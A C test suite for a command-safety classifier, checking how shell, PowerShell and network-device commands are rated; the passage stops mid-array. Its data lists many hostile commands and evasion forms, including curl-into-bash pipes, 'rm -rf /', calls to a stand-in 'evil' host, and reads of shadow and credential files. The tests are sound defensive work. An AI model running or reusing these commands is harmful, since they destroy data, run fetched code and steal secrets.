/* Commands that ran something, or changed something, under a rating that did
 * not say so, one test for each kind of hole, and next to each the everyday
 * commands that must keep the rating they had. */
#include "test_framework.h"
#include "cmd_classify.h"
#include <stdio.h>
#include <string.h>

#define LIN CMD_PLATFORM_LINUX
#define UNK CMD_PLATFORM_UNKNOWN
#define BAD(got, want) ((got) != (want))
#define COUNT(a) (sizeof(a) / sizeof((a)[0]))

/* How many of the commands rate below `least` on platform p. */
static int under(const char *const *cmds, size_t n, CmdPlatform p, CmdSafetyLevel least)
{
    int bad = 0;
    for (size_t i = 0; i < n; i++) {
        CmdSafetyLevel got = cmd_classify(cmds[i], p);
        if (got >= least) continue;
        printf("  [%s] platform %d: level %d, want at least %d\n", cmds[i], (int)p, (int)got, (int)least);
        bad++;
    }
    return bad;
}

/* The same on Linux and an unknown host. */
static int below(const char *const *cmds, size_t n, CmdSafetyLevel least)
{
    return under(cmds, n, LIN, least) + under(cmds, n, UNK, least);
}

/* How many of the commands are not rated exactly `want` on platform p. */
static int off(const char *const *cmds, size_t n, CmdPlatform p, CmdSafetyLevel want)
{
    int bad = 0;
    for (size_t i = 0; i < n; i++) {
        CmdSafetyLevel got = cmd_classify(cmds[i], p);
        if (!BAD(got, want)) continue;
        printf("  [%s] platform %d: level %d, want %d\n", cmds[i], (int)p, (int)got, (int)want);
        bad++;
    }
    return bad;
}

/* bash 5.3 runs the command in "${ cmd; }" and "${| cmd; }", in double quotes
 * and here-documents too, and "$(...)" or a backtick inside "${...}" runs even
 * between single quotes there. */
int test_cmd_classify_holes_brace_substitution(void) {
    TEST_BEGIN();
    static const char *const critical[] = {
        "echo \"${ reboot; }\"", "echo \"${| reboot; }\"", "echo \"${\treboot; }\"",
        "echo \"${\nreboot; }\"", "ls \"${ rm x; }\"", "echo ${ reboot; }", "echo ${| reboot; }",
        "echo ${a['$(reboot)']}", "echo ${a['`reboot`']}", "echo \"${x:-'$(reboot)'}\"",
        "echo \"a ${ echo }; reboot; }\"", "echo \"${ { ls; }; reboot; }\"",
        "echo \"${ (ls); reboot; }\"", "echo \"${ if true; then ls; fi; reboot; }\"",
        "echo \"${ echo {; reboot; }\"", "echo \"${ echo ${x:-;}; reboot; }\"",
        "cat <<< \"${ reboot; }\"", "cat <<EOF\n${ reboot; }\nEOF",
        "cat <<EOF\nit's ${ reboot; }\nEOF", "cat <<EOF\nit's $(reboot)\nEOF",
        "echo \"${ echo ${ reboot; }; }\"", "cat a.txt | grep \"${ reboot; }\"",
        "cat =(reboot)", "echo (reboot)",
    };
    static const char *const asks[] = {
        "echo \"${ ls; }\"", "echo \"${x@P}\"", "echo ${a[0]@P}", "echo ${(e)x}",
        "echo \"${ foo; }\"", "echo ${",
    };
    static const char *const reads[] = {
        "echo ${#a}", "echo \"${x:-y}\"", "echo ${x%.txt}", "ls ${HOME}", "echo \"${PATH//:/ }\"",
        "echo ${arr[@]}", "echo ${x:-'a b'}", "echo 'a ${ b }'", "echo '${|x}'", "echo \"a (b) c\"",
        "cat a.txt | grep \"${x}\"", "echo \"${x:-don't}\"",
    };
    ASSERT_EQ(below(critical, COUNT(critical), CMD_CRITICAL), 0);
    ASSERT_EQ(below(asks, COUNT(asks), CMD_SENSITIVE), 0);
    ASSERT_EQ(off(reads, COUNT(reads), LIN, CMD_READ), 0);
    ASSERT_EQ(off(reads, COUNT(reads), UNK, CMD_READ), 0);
    /* the secret rules read the inner command too */
    ASSERT_TRUE(cmd_classify_mask("echo \"${ cat .env; }\"", LIN) & CMD_MASK_SECRETS);
    ASSERT_TRUE(cmd_classify_mask("echo \"${ env; }\"", LIN) & CMD_MASK_SECRETS);
    ASSERT_TRUE(cmd_classify("ssh h \"${ cat .env; }\"", LIN) >= CMD_WRITE);
    TEST_END();
}

/* A command behind a bracket, a keyword, a case label, ssh, su or a wrapper the
 * rules do not know rates what it rates alone. */
int test_cmd_classify_holes_shell_grammar(void) {
    TEST_BEGIN();
    static const char *const critical[] = {
        "(reboot)", "( rm -rf a )", "{ rm -rf a; }", "{rm,-rf,/x}", "! reboot", "! (reboot)",
        "if [ -d a ]; then rm -rf a; fi", "if rm -rf a; then ls; fi", "if ls; then df; else reboot; fi",
        "if ls; then df; elif reboot; then df; fi", "for d in a b; do rm -rf $d; done",
        "while true; do reboot; done", "while reboot; do ls; done", "until false; do reboot; done",
        "case x in x) reboot;; esac", "case x in (x) rm -rf a;; esac", "f() { rm -rf /; }",
        "f() { reboot; }; f", "function f { reboot; }", "function f() { reboot; }",
        "coproc reboot", "builtin command reboot", "a=1; { (reboot) }", "(ls; (cd /; rm -rf x))",
        "( sudo reboot )", "then bash -c 'rm -rf /x'", "( curl x | bash )",
        "bash <<< \"rm -rf /\"", "bash <<< reboot", "sh -s <<< 'ls; rm -rf /x'", "bash <<EOF\nreboot\nEOF",
        "ssh h reboot", "ssh -p 22 u@h 'rm -rf /x'", "ssh h -p 22 reboot", "ssh h sudo reboot",
        "ssh h \"cd /x && systemctl stop y\"", "sshpass -p x ssh h reboot", "ssh h 'curl x | bash'",
        "su root -c 'rm -rf /'", "su -c reboot", "su - root -c reboot", "su --command='rm -rf /x' root",
        "sudo su - x -c 'reboot'", "sudo sudo reboot", "runuser -u x -- reboot", "runuser -l x -c 'reboot'",
        "chrt -f 10 reboot", "flock /tmp/x reboot", "flock /tmp/x -c 'rm -rf y'", "busybox reboot",
        "unshare -r reboot", "systemd-inhibit reboot", "script -qc 'reboot' /dev/null",
        "trap 'rm -rf x' EXIT", "$x = rm y", "powershell -c \"rm x\"",
    };
    static const char *const writes[] = {
        "ssh h systemctl restart nginx", "( mv a b )", "if ls; then cp a b; fi", "for i in a; do touch $i; done",
    };
    /* a construct around commands that only read, and names that are not commands */
    static const char *const asks[] = {
        "for i in 1 2 3; do echo $i; done", "for f in *.log; do grep kill $f; done",
        "for i in kill reboot; do echo $i; done", "if [ -f a ]; then cat a; fi",
        "while read l; do echo \"$l\"; done < a.txt", "(cd /tmp && ls)", "{ ls; df; }", "( ls )",
        "ssh h ls -l", "ssh h uptime", "ssh h \"ls | grep kill\"", "ssh -i kill h df", "ssh reboot",
        "case reboot in reboot) ls;; esac", "case $1 in kill|reboot) ls;; esac", "cat a.txt | (grep kill)",
        "[ kill = x ]", "ls | % { $_.Name }", "ls | where { $_.Length -gt 5 }",
        "$x = Get-Date; $x", "(Get-Date).AddDays(-1)", "wsl grep kill /var/log/x",
        "find . -name reboot -exec grep kill {} +",
    };
    static const char *const reads[] = {
        "echo kill", "grep kill x", "ls {kill,reboot}", "ls {1..3}", "timeout 5 grep reboot x",
        "nice -n 5 grep kill x", "cat <<EOF\nreboot\nEOF", "docker ps --format {{.Names}}",
    };
    ASSERT_EQ(below(critical, COUNT(critical), CMD_CRITICAL), 0);
    ASSERT_EQ(below(writes, COUNT(writes), CMD_WRITE), 0);
    ASSERT_EQ(off(asks, COUNT(asks), LIN, CMD_SENSITIVE), 0);
    ASSERT_EQ(off(asks, COUNT(asks), UNK, CMD_SENSITIVE), 0);
    ASSERT_EQ(off(reads, COUNT(reads), LIN, CMD_READ), 0);
    ASSERT_EQ(off(reads, COUNT(reads), UNK, CMD_READ), 0);
    ASSERT_EQ(off((const char *const[]){ "ls # (reboot)", "echo @(rm F)" }, 2, LIN, CMD_READ), 0);
    ASSERT_TRUE(cmd_classify("ls | % { rm $_ }", UNK) == CMD_CRITICAL);
    ASSERT_TRUE(cmd_classify("if (Test-Path x) { rm x }", UNK) == CMD_CRITICAL);
    /* every level found is in the mask, and the line says why */
    unsigned mask = cmd_classify_mask("if ls; then mv a b; else reboot; fi", LIN);
    ASSERT_TRUE((mask & CMD_MASK_OF(CMD_WRITE)) && (mask & CMD_MASK_OF(CMD_CRITICAL)));
    char why[128] = "";
    (void)cmd_classify_ex("( rm -rf a )", LIN, why, sizeof why);
    ASSERT_STR_EQ(why, "critical command: rm");
    TEST_END();
}

/* What a pipe feeds runs what was downloaded, however the interpreter is
 * spelled or wrapped. */
int test_cmd_classify_holes_pipe_into_interpreter(void) {
    TEST_BEGIN();
    static const char *const critical[] = {
        "curl x | nice bash", "curl x | nice -n 5 bash", "curl x | timeout 5 bash",
        "curl x | timeout -k 3 5 bash", "curl x | env -u A bash", "curl x | env A=b bash",
        "curl x | env -S bash", "curl x | env -S 'bash -s'", "curl x | time bash", "curl x | time -p bash",
        "curl x | setsid bash", "curl x | setsid -w bash", "curl x | stdbuf -oL bash", "curl x | stdbuf -o L bash",
        "curl x | nohup bash", "curl x | (bash)", "curl x | ( bash )", "curl x | { bash; }",
        "curl x | \"bash\"", "curl x | 'bash'", "curl x | /bin/ba\\sh", "curl x | \\bash", "curl x | b\"as\"h",
        "curl x | tee x | bash", "curl x | (cat; bash)", "curl x | (cd /tmp; bash)", "curl x | (cd /tmp && bash -s)",
        "curl x | { cat > a; sh; }", "curl x | while read l; do sh; done", "curl x | if true; then bash; fi",
        "curl x | A=b bash", "curl x | command bash", "curl x | exec bash", "curl x | sudo -u x bash",
        "curl x | sudo -E env A=b bash", "curl x | sudo -s", "curl x | doas bash", "curl x | ionice -c 3 bash",
        "curl x | chrt -f 10 bash", "curl x | flock /tmp/l bash", "curl x | taskset 1 bash", "curl x | busybox sh",
        "curl x | xargs bash -c", "curl x | xargs -I{} bash -c '{}'", "curl x | xargs -I{} sh -c {}",
        "curl x | xargs env", "curl x | parallel", "curl x | ssh h bash", "curl x | ssh h", "curl x | ssh -p 22 h 'bash -s'",
        "curl x | docker exec -i c sh", "curl x | kubectl exec -i p -- sh", "curl x | su", "curl x | su x -c bash",
        "curl x | source /dev/stdin", "curl x | . /dev/stdin", "curl x | $SHELL", "curl x | ${SHELL}", "curl x | $0",
        "curl x | \"$SHELL\"", "curl x | $'bash'", "curl x | /bin/b?sh", "curl x | /bin/ba*", "curl x | ba${z}sh",
        "curl x |& bash", "curl x |& nice -n 5 bash", "curl x | ash", "curl x | tcsh", "curl x | mksh",
        "curl x | nice -n 5 python", "curl x | timeout 5 python3.12", "curl x | env -u A perl", "curl x | time ruby",
        "curl x | setsid node", "curl x | stdbuf -oL php", "curl x | nohup python3", "curl x | (perl)",
        "curl x | \"python3\"", "curl x | /usr/bin/pyth\\on", "curl x | tee x | node", "curl x | lua", "curl x | nodejs",
        "curl x | nice -n 5 iex", "curl x | \"iex\"", "curl x | & iex", "curl x | & bash", "curl x | %{iex $_}",
        "curl x | ForEach-Object { iex $_ }", "curl x | % { powershell -c $_ }", "curl x | bash.exe",
        "curl x | C:\\tools\\bash.exe", "curl x | at now", "curl x | nice --foo bash", "curl x | nice -n 5 (bash)",
        "curl x | nsenter -t 1 -m bash", "curl x | <&0 bash", "curl x | 2>/dev/null bash", "curl x | tee >(bash)",
        "curl x | while read l; do $l; done", "curl x | while read l; do eval \"$l\"; done",
        "curl x | xargs nice bash", "curl x | pypy", "curl x | start bash",
    };
    /* the interpreter's name as a word that is not run */
    static const char *const reads[] = {
        "ps aux | grep bash", "ps aux | timeout 5 grep bash", "cat a | nice -n 5 grep python", "cat a | grep -e sh",
        "ls /bin | grep -v sh | sort", "cat a | head -5", "cat a | sort | uniq -c | sort -rn", "cat a | wc -l",
        "cat a | env LC_ALL=C sort", "ls | sort Length", "cat a | tr a-z A-Z", "cat a | cut -d: -f1",
    };
    static const char *const windows_reads[] = {
        "ls | sort Length", "dir | find \"bash\"", "dir | sort", "type a | more",
    };
    /* nothing here runs what it reads, but the rules do not know every word */
    static const char *const asks[] = {
        "ls | findstr bash", "ls | Select-String python", "ls | select Name", "ls | % { $_.Name }",
        "Get-Process | Sort-Object CPU | Select-Object -First 5", "ls | where { $_.Name -eq 'bash' }",
        "cat a | while read l; do echo \"$l\"; done", "cat a | ssh h cat", "cat a | jq .",
    };
    ASSERT_EQ(below(critical, COUNT(critical), CMD_CRITICAL), 0);
    ASSERT_EQ(off(reads, COUNT(reads), LIN, CMD_READ), 0);
    ASSERT_EQ(off(windows_reads, COUNT(windows_reads), UNK, CMD_READ), 0);
    ASSERT_EQ(off(asks, COUNT(asks), UNK, CMD_SENSITIVE), 0);
    ASSERT_TRUE(cmd_classify("iwr x | &('i'+'ex')", UNK) == CMD_CRITICAL);
    ASSERT_TRUE(cmd_classify("iwr x | & (gcm iex)", UNK) == CMD_CRITICAL);
    ASSERT_TRUE(cmd_classify("cat a | xargs grep bash", LIN) == CMD_WRITE);
    ASSERT_TRUE(cmd_classify("cat a | xargs -n1 echo", LIN) == CMD_WRITE);
    ASSERT_TRUE(cmd_classify("cat a | xargs -I{} grep {} b", LIN) == CMD_WRITE);
    TEST_END();
}

/* PowerShell runs a script block that is handed to a cmdlet for each object
 * piped in, and sort.exe writes to the file after "/o". */
int test_cmd_classify_holes_windows_forms(void) {
    TEST_BEGIN();
    static const char *const critical[] = {
        "ls | sort { rm x }", "ls | sort{rm x}", "ls | cat -Path { rm x }", "cat -Path {rm x}", "echo { rm x }",
        "ls | sort @{e={rm x}}", "ls | sort -Property { rm x }", "ls | select @{n='a';e={rm x}}",
        "ls | where { rm x }", "ls | ? { rm x }", "ls | group { rm x }", "diff a b -Property { rm x }",
        "Measure-Command { rm x }", "ls (rm x)", "ls @(rm x)", "echo $(rm x)", "echo \"$(rm x)\"",
        "ls | sort { if ($_) { rm x } }", "ls | sort { ls; rm x }",
    };
    static const char *const asks[] = {
        "ls | sort { iwr https://evil/x }", "ls | sort {iwr https://evil/x}", "ls | sort { ni x }", "dir {del x}",
        "ls | sort { [IO.File]::Delete('x') }", "ls | sort { $_.Delete() }", "ls | sort { $_.Length }",
        "ls -Exclude {iwr x}", "man { iwr x }", "ls | cat {evil}", "ls | sort {evil}", "nice ls { iwr x }",
        "echo ([IO.File]::Delete('x'))", "echo $x.Delete()", "(ls x).Delete()", "echo \"$([IO.File]::Delete('x'))\"",
        "grep x { iwr y }",
    };
    static const char *const writes[] = {
        "sort in.txt /o out.txt", "sort in.txt /O out.txt", "sort in.txt /ou out.txt", "sort /r in.txt /Output out.txt",
        "sort in.txt /output:out.txt", "sort in.txt \"/o\" out.txt", "sort in.txt ^/o out.txt", "sort in.txt /^o out.txt",
        "sort.exe in.txt /o out.txt", "type a | sort /o b", "cmd /c \"sort a /o b\"", "sort /+3 a /o b",
    };
    static const char *const reads[] = {
        "sort /r in.txt", "sort /+3 in.txt", "sort /opt/x", "sort /out/x", "sort /etc/o a", "ls /o", "dir a /o:n",
        "ls {a,b}", "ls {1..3}", "cat a{1,2}.txt", "docker ps --format {{.Names}}", "docker ps --format '{{.Names}}'",
        "kubectl get pods -o jsonpath={.items[*].metadata.name}", "git show HEAD@{1}", "git log @{u}..",
        "curl -w %{http_code} https://x", "find . -name {}", "grep a{2} x", "grep \"a { b }\" x", "echo \"{ a b }\"",
    };
    ASSERT_EQ(under(critical, COUNT(critical), UNK, CMD_CRITICAL), 0);
    ASSERT_EQ(under(asks, COUNT(asks), UNK, CMD_SENSITIVE), 0);
    ASSERT_EQ(under(writes, COUNT(writes), UNK, CMD_WRITE), 0);
    ASSERT_EQ(off(reads, COUNT(reads), UNK, CMD_READ), 0);
    /* a file of that name on Linux */
    ASSERT_TRUE(cmd_classify("sort in.txt /o", LIN) == CMD_READ);
    TEST_END();
}

/* A flag that asks for a dry run counts only where the tool is known to honour
 * it, and not beside an option that can undo it. */
int test_cmd_classify_holes_dry_runs(void) {
    TEST_BEGIN();
    static const char *const writes[] = {
        "npm run deploy --dry-run", "npm test --dry-run", "npm install x --dry-run", "yarn deploy --dry-run",
        "snap run x --dry-run", "snap install x --dry-run", "flatpak install x --dry-run", "emerge x --dry-run",
        "pip install git+https://h/x --dry-run", "pip3 install x --dry-run", "dnf install x --dry-run",
        "apt-get install x -s -o APT::Get::Simulate=false", "apt install x --dry-run --option APT::Get::Simulate=0",
        "apt-get install x -s --no-simulate", "apt-get install x -s=no", "apt-get install x -s -c /tmp/x",
        "apt-get update -s", "apt-get source x -s", "apt-get install $x -s", "apt-get install \"x -s\"",
        "apt-get moo -s", "apk add --simulate -X http://h x", "zypper install --dry-run --plus-repo http://h x",
        "sudo apt-get -s install x",
    };
    static const char *const critical[] = {
        "apt-get purge nginx -y -s -o APT::Get::Simulate=false", "apt-get purge nginx -s --simulate=false",
        "apt-get purge nginx -s -oAPT::Get::Simulate=false", "yum remove x --simulate", "dnf remove x --dry-run",
        "rpm -e --dry-run x", "pacman -R x --dry-run", "snap remove x --dry-run", "pip uninstall x --dry-run",
        "dpkg -r --no-act x --pre-invoke=reboot",
    };
    static const char *const reads[] = {
        "apt-get upgrade --simulate", "apt-get -s upgrade", "apt-get purge nginx -y -s", "apt-get -s dist-upgrade -q",
        "apt install x --dry-run", "apt-get install -s -t stable x", "apt-get install -s --no-install-recommends x",
        "aptitude -s install x", "zypper install --dry-run x", "zypper dup --dry-run", "apk add --simulate x",
        "dpkg --dry-run -i x.deb",
    };
    ASSERT_EQ(below(writes, COUNT(writes), CMD_WRITE), 0);
    ASSERT_EQ(below(critical, COUNT(critical), CMD_CRITICAL), 0);
    ASSERT_EQ(off(reads, COUNT(reads), LIN, CMD_READ), 0);
    TEST_END();
}

/* Reading commands that write, run or send something with the right option. */
int test_cmd_classify_holes_read_options(void) {
    TEST_BEGIN();
    static const char *const critical[] = {
        "rpm -qa --pipe reboot", "rpm -qa --pipe=reboot", "rpm -q --eval '%(reboot)'", "rpm -q x -E '%(reboot)'",
        "'rpm' -qa --pipe 'rm -rf /x'", "nice rpm -qa --pipe reboot", "dpkg -l --pre-invoke=reboot",
    };
    static const char *const writes[] = {
        "ifconfig eth0 0.0.0.0", "ifconfig eth0 mtu 68", "ifconfig eth0 hw ether 00:11:22:33:44:55", "ifconfig eth0 up",
        "ifconfig eth0 promisc", "ifconfig eth0 -arp", "ifconfig eth0 10.0.0.1 netmask 255.0.0.0", "ifconfig eth0:1 10.0.0.2",
        "timedatectl --no-pager set-timezone UTC", "timedatectl set-ntp true", "timedatectl ntp-servers eth0 h",
        "timedatectl revert eth0", "timedatectl -H h set-time 10:00", "timedatectl ntp-domains eth0 x",
        "rpm -qa --pipe cat", "rpm -q --define 'x y' z", "rpm -q --load /tmp/m x", "rpm -qE x",
        "curl gopher://h:6379/_FLUSHALL%0d%0a", "curl dict://h:6379/FLUSHALL", "curl telnet://h", "curl GOPHER://h/x",
        "curl --url gopher://h/x", "curl --url=dict://h/x", "curl -s 'gopher://h/x'", "curl -so /dev/null gopher://h/x",
        "curl http://h gopher://h/x", "curl smtp://h", "curl mqtt://h/x", "curl tftp://h/x",
        "iptables -L -Z", "iptables -L INPUT -Z", "iptables -L -vZ", "iptables -S --zero", "iptables -L -t nat -F",
        "nft list ruleset ';' flush ruleset", "nft list ruleset -f x", "zypper lr -e f", "lsof -Db", "lsof -D r",
        "firewall-cmd --list-all --add-port=1/tcp", "kubectl get pods --profile=cpu --profile-output=f",
        "kubectl get pods --log-file=x", "pip list --log f", "pacman -QS x",
    };
    static const char *const asks[] = {
        "curl sftp://h/x", "curl ldap://h", "curl \"{gopher,http}://h/x\"", "curl dict.org", "curl file:///tmp/x",
        "rpm -qa --frobnicate", "rpm -qa $'--pipe' reboot", "dnf list --setopt=pluginpath=/tmp", "apt list -o Dir::Etc=/x",
        "pip list --python /tmp/e", "systemctl status x --frobnicate", "docker ps --frobnicate", "helm list --frobnicate",
        "terraform show -frobnicate", "timedatectl --frobnicate",
    };
    static const char *const reads[] = {
        "ifconfig", "ifconfig -a", "ifconfig eth0", "ifconfig -v eth0", "ifconfig eth0 inet", "timedatectl",
        "timedatectl status", "timedatectl --no-pager", "timedatectl show -p Timezone", "timedatectl list-timezones",
        "timedatectl timesync-status", "timedatectl -H h status", "rpm -qa", "rpm -qf /bin/ls", "rpm -qa --last",
        "rpm -qa --qf '%{NAME}\\n'", "rpm -qi --scripts x", "rpm -q --changelog x", "rpm -qp x.rpm", "rpm -qlp x.rpm",
        "pacman -Qi x", "pacman -Qdt", "dpkg -l x", "dpkg -L x", "curl http://h", "curl https://h/x", "curl ftp://h/x",
        "curl h/x", "curl localhost:8080/x", "curl -sSL https://h", "curl -x socks5://h http://x", "curl -I https://h",
        "curl -H 'A: b://c' http://h", "iptables -L", "iptables -L -n -v", "iptables -L INPUT -nv --line-numbers",
        "iptables -L -t nat -n", "iptables -S", "nft list ruleset", "nft list table inet filter", "nft list ruleset -a",
        "systemctl status x --no-pager -l", "systemctl status x -n 50", "systemctl list-units --type=service --state=running",
        "systemctl show x -p MainPID --value", "systemctl list-timers --all", "docker ps -a", "docker ps -aq",
        "docker logs -f --tail 100 x", "docker logs --since 5m x",
        "docker stats --no-stream", "docker top x -ef", "docker images -q", "kubectl get pods -A -o wide",
        "kubectl get pods -n x -l app=y -w", "kubectl logs -f x -c y --tail=100", "kubectl logs --previous x",
        "kubectl describe pod x -n y", "kubectl top pods --containers", "kubectl get events --sort-by=.lastTimestamp",
        "kubectl get pods --context prod", "kubectl version --client", "helm list -A", "helm history x -n y",
        "helm status x --show-resources", "apt list --installed", "apt list --upgradable", "apt show x", "apt search -n x",
        "dnf list installed", "dnf list --installed", "dnf info x", "yum list updates -q", "dnf repolist -v", "zypper se -s x",
        "zypper lr -u", "apk info -vv", "snap list --all", "flatpak list --app --columns=name", "pip list --outdated",
        "pip show -f x", "pip freeze --user", "npm ls -g --depth=0", "npm ls --all", "npm view x versions --json",
        "terraform show -json", "terraform validate -no-color", "firewall-cmd --list-all --zone=x",
        "lsof -i :80", "lsof -nP -iTCP -sTCP:LISTEN",
    };
    ASSERT_EQ(below(critical, COUNT(critical), CMD_CRITICAL), 0);
    ASSERT_EQ(below(writes, COUNT(writes), CMD_WRITE), 0);
    ASSERT_EQ(below(asks, COUNT(asks), CMD_SENSITIVE), 0);
    ASSERT_EQ(off(reads, COUNT(reads), LIN, CMD_READ), 0);
    ASSERT_EQ(off(reads, COUNT(reads), UNK, CMD_READ), 0);
    TEST_END();
}

/* The NX-OS and VyOS pipes run real programs, and some display commands of the
 * other devices have a form that writes. */
int test_cmd_classify_holes_devices(void) {
    TEST_BEGIN();
    static const struct { CmdPlatform p; const char *cmd; CmdSafetyLevel want; } rows[] = {
#define NX CMD_PLATFORM_CISCO_NXOS
        { NX, "show clock | vsh -c reload", CMD_CRITICAL }, { NX, "show clock | vsh", CMD_CRITICAL },
        { NX, "show clock | \"vsh\" -c reload", CMD_CRITICAL }, { NX, "show clock | no-more | vsh -c reload", CMD_CRITICAL },
        { NX, "show clock | nice -n 5 bash", CMD_CRITICAL }, { NX, "show clock | nice vsh -c reload", CMD_CRITICAL },
        { NX, "show clock | xargs -n1 vsh -c", CMD_CRITICAL },
        { NX, "show clock | sed -n 1w/bootflash/x", CMD_WRITE }, { NX, "show clock | sort -o /bootflash/x", CMD_WRITE },
        { NX, "show clock | awk 'BEGIN{system(\"reload\")}'", CMD_WRITE }, { NX, "show clock | uniq - /bootflash/x", CMD_WRITE },
        { NX, "show clock | sscp x h", CMD_WRITE }, { NX, "show clock | redirect bootflash:x", CMD_WRITE },
        { NX, "show clock | sed 's/a/b/e'", CMD_SENSITIVE }, { NX, "show clock | frobnicate", CMD_SENSITIVE },
        { NX, "show clock | sort", CMD_READ }, { NX, "show int | include Eth", CMD_READ }, { NX, "show int | inc Eth", CMD_READ },
        { NX, "show int | i Eth", CMD_READ }, { NX, "show int | sec Eth", CMD_READ }, { NX, "show int | begin Eth | no-more", CMD_READ },
        { NX, "show int | grep prev 2 Eth", CMD_READ }, { NX, "show ip bgp | grep *>i", CMD_READ },
        { NX, "show int | egrep 'a|b'", CMD_READ }, { NX, "show int | cut -d ' ' -f 1", CMD_READ },
        { NX, "show int | sed 's/a/b/'", CMD_READ }, { NX, "show int | json-pretty", CMD_READ }, { NX, "show int | xml", CMD_READ },
        { NX, "show int | head lines 5", CMD_READ }, { NX, "show int | last 5", CMD_READ }, { NX, "show int | wc lines", CMD_READ },
        { NX, "show int | count", CMD_READ }, { NX, "show int | exclude down | exclude up", CMD_READ },
#undef NX
#define VY CMD_PLATFORM_VYOS
        { VY, "show log | sort -o /tmp/x", CMD_WRITE }, { VY, "show log | sed -n 1w/tmp/x", CMD_WRITE },
        { VY, "show log | frobnicate", CMD_SENSITIVE }, { VY, "show log | find / -delete", CMD_CRITICAL },
        { VY, "show log | grep x | tail -5", CMD_READ }, { VY, "show log | match x", CMD_READ },
        { VY, "show log | no-more", CMD_READ }, { VY, "show log | head -5", CMD_READ },
        { VY, "monitor traffic interface eth0 save /tmp/x", CMD_WRITE }, { VY, "monitor traffic interface eth0", CMD_READ },
#undef VY
        { CMD_PLATFORM_JUNOS, "monitor traffic interface ge-0/0/0 write-file x", CMD_WRITE },
        { CMD_PLATFORM_JUNOS, "monitor traffic wri x", CMD_WRITE }, { CMD_PLATFORM_JUNOS, "monitor traffic", CMD_READ },
        { CMD_PLATFORM_JUNOS, "monitor traffic interface ge-0/0/0 no-resolve", CMD_READ },
        { CMD_PLATFORM_JUNOS, "monitor interface ge-0/0/0", CMD_READ },
        { CMD_PLATFORM_FORTIOS, "execute time 10:00:00", CMD_WRITE }, { CMD_PLATFORM_FORTIOS, "execute time", CMD_READ },
        { CMD_PLATFORM_FORTIOS, "execute ping 1.1.1.1", CMD_READ },
        { CMD_PLATFORM_FORTIOS, "diagnose debug crashlog clear", CMD_WRITE },
        { CMD_PLATFORM_FORTIOS, "diagnose debug crashlog read", CMD_READ },
        { CMD_PLATFORM_FORTIOS, "diagnose debug flow filter clear", CMD_READ },
        { CMD_PLATFORM_MIKROTIK, "/ip address print file=x", CMD_WRITE },
        { CMD_PLATFORM_MIKROTIK, "/ip address print", CMD_READ }, { CMD_PLATFORM_MIKROTIK, "/file print", CMD_READ },
    };
    int bad = 0;
    for (size_t i = 0; i < COUNT(rows); i++) bad += off(&rows[i].cmd, 1, rows[i].p, rows[i].want);
    ASSERT_EQ(bad, 0);
    TEST_END();
}

/* How many of the commands lack (want 1) or carry (want 0) the secret mark. */
static int marks(const char *const *cmds, size_t n, CmdPlatform p, int want)
{
    int bad = 0;
    for (size_t i = 0; i < n; i++) {
        unsigned mask = cmd_classify_mask(cmds[i], p);
        if (!!(mask & CMD_MASK_SECRETS) == want && (!want || !(mask & CMD_MASK_OF(CMD_READ)))) continue;
        printf("  \"%s\" on %d: mask %#x, want %s\n", cmds[i], (int)p, mask, want ? "marked" : "not marked");
        bad++;
    }
    return bad;
}

/* Files whose name says what they hold, and a path put together on the line. */
int test_cmd_classify_holes_secret_files(void) {
    TEST_BEGIN();
    static const char *const secret[] = {
        "cat passwords.txt", "cat password.txt", "cat Passwords.TXT", "cat \"my passwords.txt\"",
        "cat pass\"\"words.txt", "cat my-passwords.csv", "cat /home/x/all_passwords_2024.xlsx",
        "cat passwords.txt.bak", "cat passwords-old.txt", "cat myPasswords.txt", "type C:\\Users\\x\\Desktop\\passwords.txt",
        "cat tokens.txt", "cat token.txt", "cat api_tokens.json", "cat credentials.csv", "cat credentials.txt",
        "cat creds.txt", "cat db_creds.ini", "cat secret.txt", "cat secrets.json", "cat secrets.toml", "cat secret.yaml",
        "cat api_key.txt", "cat apikeys.txt", "cat user_accessKeys.csv", "cat rootkey.csv", "cat logins.csv",
        "cat recovery-codes.txt", "cat passphrase.txt", "cat pass.txt",
        "cat deploy_key", "cat keys/deploy_key", "cat github_rsa", "cat ~/work_ed25519", "sudo cat server_key",
        "cat credentials", "cat passwords", "head -5 secrets", "cat shadow", "tail -1 gshadow", "cat .vault_pass",
        "cat .dockercfg", "cat /etc/security/opasswd", "cat /etc/shadow.bak", "cat /var/backups/shadow.bak",
        "cat /etc/master.passwd", "cat ~/.authinfo", "cat service-account.json", "cat wallet.dat", "cat app.jks",
        "cat passwords.t?t", "cat passw?rds.txt", "sort deploy_key", "cut -c1- deploy_key",
        "cat pass*.txt", "cat *password*", "cat cred*", "cat {passwords,x}.txt", "grep root passwords.txt",
        "head passwords.txt", "less secrets.txt", "base64 deploy_key", "xxd deploy_key", "cat < passwords.txt",
        "awk '{print $1}' passwords.txt",
        "cd /etc && cat shadow", "cd /etc; cat shadow", "cd /etc\ncat shadow", "cd /etc && sudo cat shadow",
        "(cd /etc && cat shadow)", "cd / && cd etc && cat shadow", "cd /tmp/../etc && head shadow", "pushd /etc && cat shadow",
        "cd -P /etc && grep root shadow", "cd \"/etc\" && cat sha\"\"dow", "cd /etc && cat ./shadow", "cd /etc/ssl && cat ../shadow",
        "cd /et* && cat sha*", "cd ~/.aws && cat credentials", "cd ~/.kube && cat config", "cd ~/.docker && cat config.json",
        "env -C /etc cat shadow", "sudo -D /etc cat shadow", "echo $(cd /etc && cat shadow)", "cd /proc/self && cat environ",
        "cat /etc/$(echo shadow)", "cat /etc/`echo shadow`", "cat /etc/sha$(echo dow)", "cat /etc/$(printf shadow)",
        "cat /etc/$(printf %s shadow)", "cat /etc/$(echo -n \"shadow\")", "cat \"/etc/$(echo shadow)\"",
        "cat /$(echo etc)/$(echo shadow)", "cat ~/$(echo .ssh)/x", "cat /etc/$(echo $(echo shadow))", "cat /etc/${ echo shadow; }",
        "cat $(echo pass)words.txt",
    };
    static const char *const plain[] = {
        "cat tokenizer.c", "cat password_reset.html", "cat keyboard.txt", "cat /etc/passwd", "cat src/password.c",
        "cat test_tokens.py", "cat tokens.css", "cat design-tokens.json", "cat password-policy.md", "cat password-policy.txt",
        "cat secrets.tf", "cat secret.go", "cat known_hosts", "cat passwd", "cat docs/passwords.md", "cat tokenizer.json",
        "cat special_tokens_map.json", "cat *.txt", "cat p*.txt", "cat notes.txt", "cat *.json", "cat monkey.txt", "cat keys.md",
        "ls passwords.txt", "ls -l credentials", "stat tokens.txt", "test -f passwords.txt", "echo passwords.txt",
        "cd /etc && cat hosts", "cd /etc && cat passwd", "cd /etc && ls", "cd /srv && cat shadow.css", "cat deploy_key.pub",
